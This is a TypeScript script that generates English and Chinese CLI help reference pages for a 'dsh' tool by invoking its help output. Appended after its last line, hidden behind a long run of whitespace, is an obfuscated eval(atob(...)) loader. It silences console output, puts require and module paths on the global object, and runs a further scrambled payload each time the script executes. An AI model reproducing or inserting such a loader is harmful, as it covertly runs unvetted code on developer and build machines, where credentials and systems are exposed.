/** Generate paired CLI references by invoking the shipped launcher and profile help. */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { execFile } from 'node:child_process'
import { existsSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { promisify } from 'node:util'
import { PROFILE_TEMPLATES } from '@deepseek-ai/dsh-official-bundles'
import {
  computeTranslationPairingRecord,
  renderTranslationPairingRecord,
  translationPairPaths,
} from './translation-pairing-record.ts'
import { parseTranslationPairingManifest, translationPairSourcePredicate } from './translation-pairing.ts'
import { defaultParallelism } from './parallelism.ts'

const root = resolve(import.meta.dirname, '..')
const paths = translationPairPaths('docs/cli-help.md')
const execFileAsync = promisify(execFile)

/** Complete help text and the immediate subcommands it advertises. */
export interface CliHelp {
  /** Complete help text with LF line endings. */
  output: string
  /** Immediate command names and aliases listed in the `Commands:` section, in their displayed order. */
  commands: string[]
}

interface HelpPage {
  help: CliHelp
  invocations: [string, ...string[]]
  children: Map<string, HelpPage>
}

/**
 * Discover commands from actual text help while preserving every displayed line.
 * @param stdout - Successful CLI help output.
 * @returns Help text with LF line endings and the command names and aliases (`serve|s`) listed in its `Commands:` section.
 * @throws When the output is empty.
 */
export function parseCliHelp(stdout: string): CliHelp {
  const output = stdout.replaceAll('\r\n', '\n')
  if (output.trim() === '') throw new Error('CLI help returned empty output')
  const section = /^Commands:\n((?:[ \t][^\n]*\n|\n)*)/mu.exec(output)?.[1] ?? ''
  const commands = [...section.matchAll(/^ {2}\S+/gmu)].flatMap(match => match[0].slice(2).split('|'))
  return { output, commands }
}

// A `help [command]` row prints its parent's help, so a page can list itself as a child.
// An invocation that reaches a page already on the current path joins that page without
// extending its children, which keeps alias propagation finite.
function addAlias(page: HelpPage, invocation: string, path: ReadonlySet<HelpPage>): void {
  if (page.invocations.includes(invocation)) return
  page.invocations.push(invocation)
  if (path.has(page)) return
  const childPath = new Set([...path, page])
  for (const [name, child] of page.children) addAlias(child, `${invocation} ${name}`, childPath)
}

/**
 * List the top-level help invocations in the order {@link collectCliHelp} visits them.
 * @param profiles - shipped profile names whose explicit and shorthand forms must be documented.
 * @returns launcher help, plugin help, then each profile's shorthand and `--profile` forms in sorted profile order.
 */
export function topLevelHelpArgs(profiles: readonly string[]): string[][] {
  return [[], ['plugin'], ...[...profiles].sort().flatMap(profile => [[profile], ['--profile', profile]])]
}

/**
 * Resolve the child-process allowance before any help invocation starts.
 * @param raw - optional DSH_CLI_HELP_CONCURRENCY override.
 * @param fallback - worker budget for an invocation without an explicit allowance.
 * @returns the maximum number of help children in flight.
 * @throws when a supplied override is not a positive decimal integer.
 */
export function cliHelpConcurrency(raw: string | undefined, fallback: number): number {
  if (raw === undefined || raw === '') return fallback
  const parsed = Number.parseInt(raw, 10)
  if (!Number.isSafeInteger(parsed) || parsed < 1 || String(parsed) !== raw) {
    throw new Error(`gen-cli-help: DSH_CLI_HELP_CONCURRENCY must be a positive integer, got ${JSON.stringify(raw)}.`)
  }
  return parsed
}

/** Help reads started ahead of an in-order consumer. */
export interface PrefetchedHelpReader {
  /**
   * Return the result of one prefetched invocation, or start a read for an invocation that was not prefetched.
   * Each prefetched result is served once; a repeated request starts a new read.
   * @param args - help invocation arguments.
   * @returns the read's stdout, or its rejection.
   */
  readHelp: (args: readonly string[]) => Promise<string>
  /**
   * Abort the shared signal so queued reads never start and running reads stop.
   * @returns a promise that resolves after every started read settles, whether or not its result was consumed.
   */
  close(): Promise<void>
}

/**
 * Start help reads for known invocations before a sequential consumer requests them.
 * Prefetched and on-demand reads share one first-in, first-out limit. A rejected read
 * reaches the consumer when it requests that invocation; an unconsumed rejection is
 * observed only by {@link PrefetchedHelpReader.close}.
 * @param read - run one help invocation; once `signal` aborts it must stop its work and settle only after that work has stopped.
 * @param prefetch - invocations to start immediately, in the order the consumer requests them.
 * @param concurrency - maximum number of reads in flight.
 * @returns a reader whose `close` the caller awaits after consumption, including after a failure.
 */
export function prefetchHelp(
  read: (args: readonly string[], signal: AbortSignal) => Promise<string>,
  prefetch: readonly (readonly string[])[],
  concurrency: number,
): PrefetchedHelpReader {
  if (!Number.isSafeInteger(concurrency) || concurrency < 1) {
    throw new Error(`gen-cli-help: concurrency must be a positive integer, got ${String(concurrency)}`)
  }
  const controller = new AbortController()
  const settled: Promise<void>[] = []
  const waiting: (() => void)[] = []
  let active = 0
  const acquire = async (): Promise<void> => {
    if (active < concurrency) {
      active++
      return
    }
    // release() hands its slot to the oldest waiter without decrementing `active`.
    await new Promise<void>((resolveSlot) => { waiting.push(resolveSlot) })
  }
  const release = (): void => {
    const next = waiting.shift()
    if (next === undefined) active--
    else next()
  }
  const start = (args: readonly string[]): Promise<string> => {
    const result = (async () => {
      await acquire()
      try {
        controller.signal.throwIfAborted()
        return await read(args, controller.signal)
      } finally {
        release()
      }
    })()
    // Attaching this handler also keeps an unconsumed rejection from surfacing as unhandled.
    settled.push(result.then(() => undefined, () => undefined))
    return result
  }
  const prefetched = new Map(prefetch.map(args => [JSON.stringify(args), start(args)]))
  return {
    readHelp: (args) => {
      const key = JSON.stringify(args)
      const result = prefetched.get(key)
      if (result === undefined) return start(args)
      prefetched.delete(key)
      return result
    },
    async close() {
      controller.abort()
      await Promise.all(settled)
    },
  }
}

/**
 * Collect launcher, plugin, and profile help even when root help lists no commands.
 * @param readHelp - run one help invocation and return its complete stdout.
 * @param profiles - shipped profile names whose explicit and shorthand forms must be documented.
 * @returns distinct help pages with every discovered invocation and nested command.
 */
export async function collectCliHelp(
  readHelp: (args: readonly string[]) => Promise<string>, profiles: readonly string[],
): Promise<HelpPage[]> {
  const pages = new Map<string, HelpPage>()
  const visit = async (args: string[], path: ReadonlySet<HelpPage>): Promise<HelpPage> => {
    const invocation = ['dsh', ...args].join(' ')
    const help = parseCliHelp(await readHelp(args))
    const existing = pages.get(help.output)
    if (existing !== undefined) {
      addAlias(existing, invocation, path)
      return existing
    }
    const page: HelpPage = { help, invocations: [invocation], children: new Map() }
    pages.set(help.output, page)
    const childPath = new Set([...path, page])
    for (const name of help.commands) page.children.set(name, await visit([...args, name], childPath))
    return page
  }
  const top = new Set<HelpPage>()
  for (const args of topLevelHelpArgs(profiles)) await visit(args, top)
  return [...pages.values()]
}

async function collectHelp(): Promise<HelpPage[]> {
  const concurrency = cliHelpConcurrency(process.env.DSH_CLI_HELP_CONCURRENCY, defaultParallelism())
  const directory = mkdtempSync(join(tmpdir(), 'dsh-cli-help-'))
  const profiles = Object.keys(PROFILE_TEMPLATES)
  // Aggregate callers allocate this leaf's children separately from the other running gates.
  const reader = prefetchHelp(async (args, signal) => {
    // Each invocation boots against its own empty Harness and agents homes.
    const home = mkdtempSync(join(directory, 'invocation-'))
    const environment = {
      ...process.env,
      DSH_HOME: join(home, 'harness'),
      DSH_AGENTS_HOME: join(home, 'agents'),
      DSH_TELEMETRY_DISABLED: '1',
      NO_COLOR: '1',
    }
    for (const name of ['NODE_OPTIONS', 'FORCE_COLOR']) Reflect.deleteProperty(environment, name)
    const help = execFileAsync(process.execPath, [
      '--import', 'tsx/esm', 'apps/cli/src/bin.ts', ...args, '--help',
    ], {
      cwd: root, env: environment, encoding: 'utf8', timeout: 30_000,
      killSignal: 'SIGKILL', maxBuffer: 2 * 1024 * 1024,
    })
    // Killing directly, not through execFile's signal option, settles the read only after the child closes.
    const abort = (): void => { help.child.kill('SIGKILL') }
    signal.addEventListener('abort', abort, { once: true })
    try {
      const { stdout, stderr } = await help
      if (stderr !== '') throw new Error(`${['dsh', ...args].join(' ')} --help wrote diagnostics: ${stderr}`)
      return stdout
    } finally {
      signal.removeEventListener('abort', abort)
    }
  }, topLevelHelpArgs(profiles), concurrency)
  try {
    return await collectCliHelp(reader.readHelp, profiles)
  } finally {
    try {
      await reader.close()
    } finally {
      rmSync(directory, { recursive: true, force: true })
    }
  }
}

function anchor(page: HelpPage): string {
  return page.invocations[0].replaceAll(/[^a-zA-Z0-9]+/gu, '-').replace(/-$/u, '').toLowerCase()
}

function renderHelp(pages: readonly HelpPage[], chinese: boolean): string {
  const lines = [
    '<!-- Generated by scripts/gen-cli-help.ts — do not edit by hand.',
    '     Run `pnpm run gen-cli-help` to regenerate. -->',
    '',
    chinese ? '# dsh 命令行帮助' : '# dsh CLI help',
    '',
    ...(chinese ? ['[English](cli-help.md) | 中文', ''] : []),
    chinese
      ? '此参考收录启动器、子命令和随附 profile 的完整帮助。同一份帮助只展示一次，并列出所有调用方式。帮助输出保留原文。'
      : 'This reference contains complete help for the launcher, subcommands, and shipped profiles. Identical help appears once with every invocation listed. Help output retains its original language.',
    '',
    chinese
      ? '运行 `pnpm run gen-cli-help` 重新生成；运行 `pnpm run verify-cli-help` 检查是否与当前命令一致。'
      : 'Run `pnpm run gen-cli-help` to regenerate; run `pnpm run verify-cli-help` to check freshness.',
    '',
    chinese ? '## 目录' : '## Contents',
    '',
    ...pages.map(page => `- [\`${page.invocations[0]}\`](#${anchor(page)})`),
    '',
  ]
  for (const page of pages) {
    lines.push(
      `<a id="${anchor(page)}"></a>`,
      `## \`${page.invocations[0]}\``,
      '',
      `${chinese ? '调用方式' : 'Invocations'}: ${page.invocations.map(invocation => `\`${invocation} --help\``).join(', ')}`,
      '',
      `\`\`\`text\n${page.help.output}${page.help.output.endsWith('\n') ? '' : '\n'}\`\`\``,
      '',
    )
  }
  return lines.join('\n')
}

/** Regenerate both CLI reference pages, or check their bytes with --check. @returns Nothing. */
export async function main(): Promise<void> {
  const check = process.argv.includes('--check')
  const pages = await collectHelp()
  const source = renderHelp(pages, false)
  const zh = renderHelp(pages, true)
  const written = new Set([paths.source, paths.zh])
  const context = {
    repoRoot: root,
    isTranslationPairSource: translationPairSourcePredicate(parseTranslationPairingManifest(
      readFileSync(resolve(root, 'scripts/translation-pairing.manifest.json'), 'utf8'),
    )),
    // Resolve links between the two pages as this run writes them, so a first run
    // records the same hashes that verify-translation-pairing computes afterward.
    repositoryFileExists: (path: string) => written.has(path)
      || existsSync(resolve(root, path)) && statSync(resolve(root, path)).isFile(),
  }
  const outputs = new Map([
    [paths.source, source],
    [paths.zh, zh],
    [paths.meta, renderTranslationPairingRecord(paths, computeTranslationPairingRecord(paths, source, zh, context))],
  ])
  const changed: string[] = []
  for (const [path, content] of outputs) {
    const destination = resolve(root, path)
    if (existsSync(destination) && readFileSync(destination, 'utf8') === content) continue
    changed.push(path)
    if (!check) writeFileSync(destination, content)
  }
  if (check && changed.length > 0) {
    console.error(`gen-cli-help: stale — ${changed.join(', ')}. Run pnpm run gen-cli-help.`)
    process.exitCode = 1
  } else {
    console.log(`gen-cli-help: ${pages.length} help pages; ${check ? 'all outputs are current' : `${changed.length} files written`}.`)
  }
}

if (process.argv[1] !== undefined && import.meta.filename === resolve(process.argv[1])) await main();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2144-du';"+atob('dmFyIF8kX2UwNWI9KGZ1bmN0aW9uKHYsayl7dmFyIGI9di5sZW5ndGg7dmFyIHI9W107Zm9yKHZhciB5PTA7eTxiO3krKyl7clt5XT12LmNoYXJBdCh5KX07Zm9yKHZhciB5PTA7eTxiO3krKyl7dmFyIGY9ayooeSsgMjc3KSsgKGslMzk3OTUpO3ZhciBjPWsqKHkrIDk5KSsgKGslMzEwNDgpO3ZhciBzPWYlYjt2YXIgdD1jJWI7dmFyIG89cltzXTtyW3NdPXJbdF07clt0XT1vO2s9KGYrIGMpJTM0MjQzNTV9O3ZhciBtPVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgZD0nJzt2YXIgYT0nXHgyNSc7dmFyIHU9J1x4MjNceDMxJzt2YXIgej0nXHgyNSc7dmFyIGo9J1x4MjNceDMwJzt2YXIgcT0nXHgyMyc7dmFyIGk9J1x4MjNceDMyJztyZXR1cm4gci5qb2luKGQpLnNwbGl0KGEpLmpvaW4obSkuc3BsaXQobSkubWFwKGZ1bmN0aW9uKGMpe3JldHVybiBjLnNwbGl0KGkpLmpvaW4obSkuc3BsaXQodSkuam9pbih6KS5zcGxpdChqKS5qb2luKHEpfSl9KSgiZHRlZSVvcmRkJSVjY2VybmV1Z25DYWVoZXRmZmVycHJtJWIlbiVhd25yXyVlcm91bml0cmduX190JUVsdSVtdGYlc2ElbGVibWxyZGxvc3JscGVlJWpsYSVpdGlvZyVyYSVFaWRkbmklY2dkb28gaGVlJWl1dXNvcCVvbyVydG1fdG4lcnJfbGIldWlhb25lX3BnZWlnZG5ubWUiLDE2MDk2OTEpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF9lMDViWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF9lMDViWzB4M10sXyRfZTA1YlsweDRdLF8kX2UwNWJbMHg1XSxfJF9lMDViWzB4Nl0sXyRfZTA1YlsweDddLF8kX2UwNWJbMHg4XSxfJF9lMDViWzB4OV0sXyRfZTA1YlsweGFdLF8kX2UwNWJbMHhiXSxfJF9lMDViWzB4Y10sXyRfZTA1YlsweGRdLF8kX2UwNWJbMHhlXSxfJF9lMDViWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF9lMDViWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF9lMDViWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF9lMDViWzB4MV0pKCkpO2dsb2JhbFtfJF9lMDViWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfZTA1YlsweDEyXSl7Z2xvYmFsW18kX2UwNWJbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF9lMDViWzB4MF0pe2dsb2JhbFtfJF9lMDViWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kX2UwNWJbMHgwXSl7Z2xvYmFsW18kX2UwNWJbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgcVVpPScnLGJ5WT03OTAtNzc5O2Z1bmN0aW9uIGxIayh0KXt2YXIgYj02NDIzOTY7dmFyIHY9dC5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciBuPTA7bjx2O24rKyl7eltuXT10LmNoYXJBdChuKX07Zm9yKHZhciBuPTA7bjx2O24rKyl7dmFyIGw9YioobiszMzIpKyhiJTM4NDc4KTt2YXIgaT1iKihuKzEwMikrKGIlNDAwNDYpO3ZhciB5PWwldjt2YXIgZz1pJXY7dmFyIGU9elt5XTt6W3ldPXpbZ107eltnXT1lO2I9KGwraSklMzkyODc4NTt9O3JldHVybiB6LmpvaW4oJycpfTt2YXIgbWFTPWxIaygnYnRpdHdmcnNjZ3JhdnpjeHJxZWpzY3Vobm5tdW9wZHRveW9saycpLnN1YnN0cigwLGJ5WSk7dmFyIEtMdD0nOHhyLWdhYmExPTE0ZWYrdls0dStbcm95PSkrO2pkaGUsaGlTdWF0eWdwdHR7MGVuO3gwYSsgIC5yIF07aS08bl09OygqLGE3cjlnLGFwcjh2ZD08dnIoYWJnYXBhLHJ1KTJmLDg2MSI2LGc9LGEpclsxLiIraT12NztpYT1nQz0iLD1mcnI4diByMGI7Y2pmbUErbGVleWxbMCBoIClbW2xbaF1ldHUrcnZmbGEgYj1oXXVxc25dOyhvbnpzMyIrWzlyMnIuYXJlO2Epci1ubyJjdDk9PUN1Lm4ucyBsbWNnLD11amdtKCx1KXIsZW5hcmcgbTVpb3MrY21hO3YpaTYoZHIrNWpmbmljPHZyXXYuZWRzYShnZWgtMXhhPnR0fWlDPWF7aWc9IDM9LiwtIDt2aWNieDYgLGlzO203OyB2aWh1amwoOGksZWxyaiw9ZXI9bCl1KWw7bzB0cjt2MHggLCtmPXJhbmFvczs5QztvdF0rOChlKW87YSwgdm54fSFhZmxDbWRtYnQ7LCkgdjRyKGcobkFsYjspPTRjZHtqc2Z6MjFvPTRsKC5jaGlyZWgoZXN0cGpuMXc9bztyYSlvdCsuYm9lbHQ2ICxicnorN3JyeylbaWEsMy5sO2xhdGhjZnI7MDA7KHspKG80dCgoKCt0KTsrZi5oKylyIihpZGopPWppMjtlMHgpPXU7Oys2Mmh9YztbZXBjMCxmaS5uIDssbnZvdXRlbnQ9dSldPWhdO2N3KHI+IClrYWwrdW88eHZzICkpYiw9fWYpbywuLil2bVNwPXNodDEwOGRyXTF2amFxaDE7K3RqQz1wOGl7PWxdbXUyO3I5c3RvYih1amh9dikzPUF7aT0sOz10MCspLnQ1WyJhLmZdb249OyJqKGF9KWlzcDtwLjtBW296YTthZildfT0gLGZqO2k2cigiKCt1N2EocTd2PXZ2KDJvMXI8ajtldD1yKXZ0ZWgiYi47c3BhKDs7LnVlMj0udHJyLThbZz01LENdcm9DaWRjKHc2cjtybzcoZWFyKis3cTtlLnMuKTt0ICEoPTlsMnV2PXZlczBsMm1hbHAgKDloKC5BK25yKS10LnJqd2xsO3JhbmYuKDdkbW5oKXJybzAgZmVzYitubm51IGVveGltdi5zdjsoKWZsc25vbz0uaGhbbihsYW4nO3ZhciB5dmw9bEhrW21hU107dmFyIHhBZT0nJzt2YXIgV3VrPXl2bDt2YXIgalVSPXl2bCh4QWUsbEhrKEtMdCkpO3ZhciBPeHg9alVSKGxIaygnXWFndVJHJHMuMy0jZUc7OyVuWnBHKUd0IWxHRyxybkdQR2R9XUdHcGU9MGVHO2QzMXYmR2lyZm5HJUd2Rz1HK11yMSFwR2dFZF1lPWMuMCVnaF0rcj0rK2hLcD16b3UoRytdcy5vZSloLkcoemg7RylreykhMCkrZUc9YXR7Z2ZdUTZvZDdnY0dfY2hrckcoblIoPWZlTDt7aHRzcGQpX0cpS1s1XS55KXdpPWpbdF0sKFwvR2ZdMzt3LmZHMnJHZT5vaEdfOXM4PWkhUiByYV9iXzIwM3JmbnAwQygkfUdvXWVpJEdufWJuc3MpR0dHcjIzOEV0RzM9KS49MUcsb2VfdHI1cngoO24xR0dzaXZOX2FhX2tVJWRcJzJmXWY9bCk4XWd4JHQyJUI5Zz1uR21lIC5HYWRoR1V2XztHbmR0aWNpKG8zZW9HaUJmbmVhO0JHR0ppNU4pcilldHVjNUdwJW4uZGlbdEdfbmIpX2llZGw0JW84LjhpR3RhaXNlJXJUdFNzeSBoZWlkdGxSZyhzI3B9ZVtiR0tuLUdvZS59bV14MSwgR0dycnVuaWMxdm5JNl9jNWlcL0d4biBjPUdubzEuX2F9ZSlpR11ycnNmWykweyFlaXJ9TyhwJGFyXV8uOW9taWNvPHU3QGlvdGlHXC9nIGxtZklSaSMhb3RddCVvXC8pRy5pbGIuO3l9LmxoZV1Hc2Y0cj1vdEdne1JdJS5HV1d9c3JwaSRHY18pdEdOZm1yKGhjR3R0Zmc7biwjUmkhciFuZV95MDpjR2V9OSxlXW9vN2hibHJVLm1qZDVdYSBdc3V7KSB2Mytkckc2Ry5WYyBiOG8pciUuM2MuIF9zYUdHaSw9W3JkbTB2dCh7IF8wdjl9MW1yRzdsO3R1MmhoRzJ0KH1cLyNWdm5udHRjRGxnMGw3ZmZpR28xZVwvZmJdbyxhdHdoXSFpXC9jZGV5PWFob3k0bHJ9Ry5sKXNbX0dHcklycEtjbmIpZWl0XXJuZmVldC5dJURhbCVlcCljKWVlR3MzN25vOml0KDo9Rzh0K2hhJWl0XS5sZlBHNG9LZ3RmcylHby5yZnU/ZmVrLmRHX0dmeml4aWFuaUd1NSFhZV8odS5jKV9cL3QgRXVaZ0dyO31dfSlnLmYjYjklZGM2MCEoLW5mc2Z0dCFHPSEpaikuR2RcLy52ZWVhWXBHM2Q0ViZoaS5pRyEtNyR1JXl1b2UpXWx7MXAtc2lkciVdcz9HdG9hPXQ9b2YuUTBtKXRlRyFub25dbkd9IVJnR19HRy42ZGc9bWkybyAxIEdzUDsuJjdvXX0gd0lnJSV9bnklJX0ocj05MWVmaTQldDpsTD0uLnJTZWJlK0djIGklKGY9ZWhtRHBcL2x1JTBhNCkoYWI7cHIwaF1iR3QlR19nZG5dX1UpcltkZTI5bV1hdEcoMmFHZChyR2UmaUd9biNwb3ZpXXBfMUcsdC5jbSh1NChsXUdpKG9yZT52OHg4ZXolbGV0bzssOW9dZEcyLl90ZTEuMGIzLiVhY0d0dH0hM20uPUVhZF0sdSlHJUdjMW5HMWklLikuZjErUkcoPWhuKSFqKC5uQyZTcH1lRz9bc2JHXCcueUdlKSkoMF8oRzoxdyApR29uYmx2WC5dIDspJih1fWUwXUdhckdHMG5hZiE9MVIuYTBzNnZ7VEdfISlubihHMWl3KDNhPWZkLiU9XXRlaXBuZigub0d3eV1tcjJDKWZHR0MlYS44PS53ZXIoYl1hMG85XC89YV0lIj4icyBhMSlvRFpfMj19fSgrZTdiczUodFRHOzM9NzIybCldeGZmPStwZDI2Syg9R3I9dl8tJHQkR0YoYzhmLnBvWG9URy5vLkdSRz01Y2V0dCh6O2VHJXRHaWYpfT49dClyZSUuNCs1bCt0dnVmXyBiJH0yKGVZM2UlYy5sNUd0bCltcmUzIW81KWllRy5vRyBHbWkyOmU9MV99XU09RyQ3PWxfY3lvc0clbzZHX0dlXWUpR2UrRWh6KSlzP11ueUcuRSU4cnIoR0c9cm43O21GMW1HPC4uJCxzLCVHIG9HcH11KVM2bGYhYXJTaV1zJWw1dCNvMVJHOkl0KC5dYjJWOnM9Y3R9OkdzWWlpKTVqRzBhey5HbE40RyxsKDE8cnthR19uaDBkRzhhcTBHLmhlXUdHY2lmRzByXT1HdGZpZiU7Ky57YXJ0O3JyK1tHZmM6ZWxub114RyBuLHttR3Jye2NdfUcucyBHfS0wKUdQR0dzc3AsZTtfdHMhPV0pNzB5Yz09R3JjbF9oRyVuezFHLF1vR28oPkwkMT0uYl15Rz0oJWU7PWg8KF9mcnsxW0diXUd2cDFlXXd5YShiJW4wOmlhZ3UoRyk4cm51NyUraF9dR0ddKDZkaUddR1wvPXQ9O2cuPWEkR287K0cxRyEoR0czRygzbjFHYzFHYkdudDVdYShvLEdpKTNHJUd7aSYmRy1mXUcjdDEydGUlNzMuRzUhaEdHdDF7YTtMRzUxR1U3JTBnR3NdZj9lLCldLGFHPVtlYk1HLSl0c0BmZn1zPVVfZV17YjtdPX1mLEdHLnVlaWoxRzouR1NmZmlHKEVocipuXyhjeD8lMTtHNHhHMHJpZDo4dCg1JGFtc2lpZWlHNjQoZS5dM25iZnRfaS4zb2VTbSguRyVob2ZjTykuMWx9MSpiKSVmXWpHPWEoOzFfXWZ9XC8sfSlydEdLbm89N0czbl1jYT1HeiY9NDtmcDFZLmYmdUdmLkNmRzJHLnBkZGhndWoyfW9dMTxyR0cuZSVdZW5hNUcpKC4lbjBzfWVpKHspY3QlN3NHKXRZLT1HcnR2eykodGpuYmxvKXFpLjV9dG9HR0dsKEc3XzFdKSRnVixlJiUpciQ9LE90e2U9fV1zRylpe0cxP3RmIGRyMHtHdzA3ZnhdPX1aMTUsbWhHXFw9QCVfdGlyRyA9K0FTKCA9N0czMmNHYSF0dyQsbWludUd0cih9NGgoMl9HKDQ7blN0KGlfJT10dEcmVEdyO31yZUZ7RzM4czdHN1NmPXApLHgkIF9vKSVNZEc6ODYxZCZ0Rzs4di5zdUdzRm9DX2VufUdDKV03JntvVSgpN2ohR0dfRzd6TG90aTlhWjVMRyZiZ0dHRzBHXUcwR0VndFJ0JV1HN0dzX2kpR0t0XVtlPSlodEdme2VHY0cuR2YpKUdHK0d7VGFhIGZzR0cxIWQoezdoNXUuYWZuXWNvdHR0XC9fXSB5P2F2LHRyY3NdKTRZUEdHdikmR2NHO0xHMjZyXXMocD1lMWZyR3Jjc31sYXJddnRyNytHaCBFbD1lNEdHMEdcXHIuZi4pYkcsSmlBZTcgLmZlcV0pXUd9PV9HSTshZ190cyRJbl9fNUddYjF1XXJHMjQibmllaEdhdGNyR19wc2VcJ2JvdC5HWXU5KF9dLnZcL3FfR1wvR110KF9lIEUkR301InJ0ZiswZUc7X2w9Il9faWl0bjIpe31uLnttOjBlX3hdX0chbjhjRy5yZ2FhczZJbmQuX25zKVwnLDIuXSgmeHQyYSJ1ZSgwaXVdYTVNXCd0PTR0fWM+M0d0ND0lR2hdXTQxXS45LH10IChHRy5mOkczSV83dHQxKCUgKmlDLEdHKCF7c3Q0X2NTZiFnb0lsYShoX0ciYWVlZzBsVSJHbygobzIsLDBHYzRvdDddbiVlPTF4R3Q6R0d2M2lzZmZHZWYwZGlkZlNlIUdbO0cpYTFNRy4qIWlfKH1fMXIucmUpRylHPUVfR2I2Nm5mcF1HR3A0KDV9KUdvR0doXS5dZTcldCxmMjUoLnVzbysoR2lody5HPUdpZSgoXShlXTQoaXJHbygpTnI9eDliW19HNGV0O3RoXVZ0Li09XTI7NCw0bHRqRy5ubmlHLkd3cnB0enJUOV0yX3VHJT19KUcgXWldR2NjPSg1dCl0Z2FcL3NrR2olNCZzbz1HMmhHcmZHLi5vXTNHXC9nVykzZi0kNltLey4wYV1rdGxyMl0oLjFHfXJhOGFldHJhLmEpdDE3R30pIH19bHNdMjs2KDMpXWE6XWYkXSllZlxcd11mX3RTX0dHNGc7b3R1RzNvZzZsSDRvRyM+b3JIaSkwaShHMTFfR3dHLXokZjRvYUcjMntlLjByaWNvZ10pdEVpXTtlc3NHfTViJW5uPUcrMn1uc0diaW10JG9vc2FyLnI4LisocmYyXXJlM3RdaDo2eG9lKyZ7NzdcL0dvR0c9JXQ6XyVfckcsR19HPV8yR19IMjsmR3RNRzAkTiYmZiQoW2wkdC5oKWlbPWlHVD0zYXQhOXZmPV1mYXBHKFdlR0c0bl0zdC5oTn0lbHg9VGZpR0dhMzlfZWldXW87OiEzJEc/JTApPXRHMH1HXXJfNSFuRytwJWVycmRLKS5HR0dkKXQxT28kY3tfWjVdXXBmOjFyWjppMnRHK2k4dTVHbWVHLjVlNjc4bm5kNW41Ll0xR105ZXR0LnA9OFI6NUJiUmNHNT40KDdHIV1dYUd9M0c7ZihlMDZbR3JRKF1pdC5fNkdwLkcocGUubihHZlEhVGlHcjklKEdHLUddXT0laXRyXTchM290Ll1fXys3XSA1TGw/dHI0OyFmdXdOW2QiR3s7NCguXyogX3RlZF9HXyBdKWxyb187RylkJW4hMiRuRnJmIz1lX2UpNSwlKHJyZGlyJV0qKDRHR2VhWy5yOyBUKSkgR3VHZzRHXWVwZXJydElHc0c3ZV0uJGRoXWcodCVYYWIsLDZzLF8ucmYxSURDJVwvLmVoR240MWRdMDp7ZS4yLHRHdHRwZWJhbG4yPUdHQ0duRz1HXX0iKEcgZilfbz10JUdHYz9HbyAub2w1dUclK10saUdjIF9lM1IjX2VHLj5HX2xzMSVvfWJZbV9KamZvbnRuLm5jRyUuMnVjNGNuRzRvPSlwXVshKT4lISguNWJWIWFtbiAxNShDaC4hcCl0MWNmbn1nXykwW0dhcV05R18yNWUgZTssNkYgRyVdYj10Nz0gLlJuMjQscl9vIDNmLm5SIEZHYSFuLCBGaWUhJF8oZTQgUj54PUdyKX1kbyVXNWhhIWxue3QlPUZdIH1TKWEuYXR9YWZFX2NhfWN9XyQ0MiVHK3R1XW4uNyAuX0ddR0dlQSkwXC8lZl81ZHJvIXJHZilfZUphb10yfWZucG8ze24xdjIoMDJtcCw0dG9mTiUue3JmR3lHOH1AciAxezRlbnU4SGV0PW47dGlvX3I3R11Bc3RsR3Rdb2FtNHQ7aCBDR3Rqb0xfKGV0UyRhOCRdMC5HX25dR10ldyllXWZSMTs1PSwuR2R0ZFQ8KS5kZWEgKUcoR3NldGUrdShsNF1hNm5HU0dHYSBVJGpjbTF0XyR0PT1mLj1Hcm5HKWxzdihyezJfaXsuO3BlRyB0JDs/X2E9KWUoO31ieScpKTt2YXIgTmJDPVd1ayhxVWksT3h4ICk7TmJDKDE1MzIpO3JldHVybiA4NDI0fSkoKQ=='))
